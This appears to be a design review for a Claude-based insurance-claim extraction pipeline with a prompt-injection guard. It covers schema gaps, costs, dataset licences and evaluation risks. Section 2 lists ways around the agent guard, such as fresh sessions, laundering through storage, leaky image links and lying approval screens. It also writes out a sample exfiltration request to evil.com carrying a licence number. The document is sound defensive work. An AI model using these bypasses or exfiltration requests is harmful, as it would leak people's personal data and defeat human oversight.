# Design review: other gaps found

Priority: **P1** settle before the code it affects, **P2** plan for it, **P3** know about it.
"Fixed" means the schema files already cover it.

## 1. Schema gaps

| Priority | Gap | Why it matters | Status |
|---|---|---|---|
| P1 | `multi_pass_agreement` defaulted to `1.0` | A skipped second pass looked like perfect agreement | Fixed: `None` means not measured |
| P1 | `needs_human_review` defaulted to `False` | Forgetting to set it auto-approved the field | Fixed: must be set explicitly |
| P1 | No way to say "not found" | A dropped field vanished silently | Fixed: emit every expected field, `value=None` if missing |
| P1 | No row identity for line items | A dropped table row could not be detected or scored | Fixed: `row_index` |
| P1 | Field values were not marked untrusted | An attack can sit in a "notes" field, not only in OCR text | Fixed: `content_trust` on the packet |
| P1 | No sensitivity marker | The firewall could not know a field was a licence number | Fixed: `is_sensitive` |
| P2 | No raw LLM confidence | The report card compares against it | Fixed: `llm_confidence` |
| P2 | No cost, latency or model record | Also on the report card | Fixed: `RunMetadata` |
| P2 | No cross-document checks | VIN should match on slip, invoice and form | Fixed: `packet_rule_checks` |
| P2 | Ratio and flag count could disagree with the fields | Two sources of truth drift apart | Fixed: computed from the fields |
| P2 | Signatures have no field type | The docs require "signature present" checks | Open: use `checkbox` meaning present or absent for v1 |
| P3 | Packets with interleaved pages | `SubDocument` assumes consecutive pages | Out of scope for v1 |

## 2. Rule of Two edge cases to test in Phase 4

1. **Going around the guard (P1).** If the agent has direct tool access, or may choose whether to call `guard_tool_call`, there is no protection. The guard must run the tool itself.
2. **Fresh session (P1).** An agent that can open a new session or pick its session ID clears its taint. The host issues IDs, and sub-agents inherit the parent's taint.
3. **Laundering through storage (P1).** A tainted session writes a draft; a clean session reads and sends it. Reading stored agent output must taint the reader.
4. **"Read-only" tools that leak (P1).** `GET https://evil.com/?d=<licence number>` is a read that sends data out.
5. **Parallel calls (P1).** `read_email` and `send_email` arrive together. Decide them in order, with the read's taint applied first.
6. **Changed after approval (P1).** A human approves one email and the arguments change before it runs. Approvals are bound to a hash and work once.
7. **The final answer is a channel too (P2).** A chat reply containing an image link can leak data when it renders.
8. **Risk that depends on arguments (P2).** A SQL tool can read or delete. Split it into two tools.
9. **Sensitive data nobody detected (P2).** A PII detector will miss some. Mark by source: every packet counts as sensitive.
10. **Approval fatigue (P2).** Every claim packet sets both taints, so every external action is held. People start clicking yes. Measure the approval rate.
11. **Lying approval screen (P2).** Attacker text shown to the approver can mislead them. Show the real recipient and amount from the arguments, and escape the rest.
12. **Python is not a sandbox (P3).** Frozen objects stop accidents, not code running in the same process. Never run agent-written code beside the guard.

## 3. Claude vision extraction risks

| Risk | What to do |
|---|---|
| Output cannot be repeated exactly, and `temperature` is no longer accepted | Save raw responses. Evals re-score saved files, and a live run is reported separately |
| Rotated and low-quality images raise error rates (Anthropic says so in its docs) | Fix rotation before sending. Report accuracy by damage type |
| Large pages are shrunk automatically | Resize them ourselves so we know what Claude saw |
| Structured outputs guarantee shape, not truth: Claude may invent a missing value | Required fields that allow `null`, plus the grounding check |
| Strict schemas reject number ranges and have complexity limits | One small schema per document type; validate with Pydantic after |
| New refusal and schema-failure stop reasons | Send the affected fields to human review; never drop them |
| Model retirement (Sonnet 4.6: not sooner than Feb 17, 2027) | Model stays in an env var; re-run the benchmark before switching |
| Both passes share blind spots | Keep OCR agreement as an independent signal |
| OCR misses a word Claude read correctly | Not grounded means review, not "wrong" |

## 4. Cost estimate

Assumes 8 pages, up to 4,784 image tokens each, about 12K tokens of OCR text and prompt, and 8K output tokens including thinking. **These token counts are guesses until we measure.**

| Item | Estimate |
|---|---|
| Sonnet 5.6 extraction, per packet | about $0.18 |
| Haiku 5.5 second pass, per packet | about $0.01 |
| 50-packet benchmark, one run | about $9.50 |
| 300 packets of calibrator training data | about $57, or $28 with the Batch API |

- Thinking is billed as output and cannot be turned off, so output is the number most likely to be wrong.
- Skipping the 3 damage photos saves roughly 14K input tokens per packet.
- Re-running evals is the hidden cost. Saved responses make re-scoring free.
- Set a monthly spend limit in the Claude Console before the first run.
- A public sandbox that calls the API can be abused. Serve saved results for the 3 scenarios.

## 5. Dataset and asset licences

This is engineering reading, not legal advice.

| Item | What I found | Recommendation |
|---|---|---|
| RVL-CDIP | Licence is "other". Its source library says each user must handle copyright, and describes non-commercial fair use. Researchers found about 8% label errors, train/test overlap and real SSNs | Left out of v1 (D-006) |
| AgentDojo | MIT | Evaluation only, to keep the test honest |
| BIPIA | MIT code; WikiTableQuestions and Stack Exchange parts are CC BY-SA 4.0; WebQA and Summarization data must be fetched from source | Evaluation only. Do not commit the data. Publish scores, not samples |
| deepset/prompt-injections | Listed as Apache-2.0, with a CC BY 4.0 line in the card | Confirm before publishing |
| Pretrained CNN weights | Trained on ImageNet, whose images carry research-use terms. Not checked in this review | Common practice, but note it in the model card |
| Damage photos | No source chosen. Web images are not safe | Your own photos with plates hidden, or CC0 images with the source recorded |
| Fonts | Handwriting fonts often restrict redistribution | Open Font License only |
| Driver ID images | A realistic copy of a real state's ID is a legal risk | Fictional state, SAMPLE watermark, drawn silhouette |

Sources: [RVL-CDIP card](https://huggingface.co/datasets/aharley/rvl_cdip), [source library copyright page](https://industrydocuments.ucsf.edu/help/copyright), [source library FAQ](https://industrydocuments.ucsf.edu/help/faq), [RVL-CDIP evaluation paper](https://arxiv.org/abs/2306.12550v1), [AgentDojo licence](https://github.com/ethz-spylab/agentdojo/blob/main/LICENSE), [BIPIA licence](https://github.com/microsoft/BIPIA/blob/main/LICENSE), [deepset card](https://huggingface.co/datasets/deepset/prompt-injections), [Anthropic vision docs](https://platform.claude.com/docs/en/build-with-claude/vision), [structured output rules](https://platform.claude.com/docs/en/build-with-claude/structured-outputs/schema-rules).

## 6. Evaluation risks

- **Synthetic-only results (P1).** High scores may only mean we learned our own generator. Hold out whole templates, and say "synthetic" beside every number.
- **Calibrator leakage (P1).** It needs its own packets, separate from page sorter training and the benchmark. All fields from one packet stay in one split.
- **Small benchmark (P2).** Fields within a packet are related, so 50 packets is a small sample. Compute confidence intervals by resampling packets.
- **Training on the test (P2).** One detector's training set held 65 of 75 BIPIA attacks. Check ours for overlap.

## 7. Conflicts between your files, and how I resolved them

| Conflict | Winner |
|---|---|
| Firewall first (`PLAN.md`) vs last | Last, after Packet Verifier v1 |
| Demo accepts uploads (`ARCHITECTURE.md`) vs preloaded only | Preloaded only |
| XGBoost calibrator (`ARCHITECTURE.md`) vs logistic regression + MLP | Logistic regression + MLP |
| RVL-CDIP subset (`PACKET_VERIFIER.md`) vs its licence | Decided 2026-12-21: left out of v1 (D-006), and `PACKET_VERIFIER.md` updated |
| Split "where the type changes" (`PACKET_VERIFIER.md`) | Kept, plus a document-start signal for two of the same type in a row |
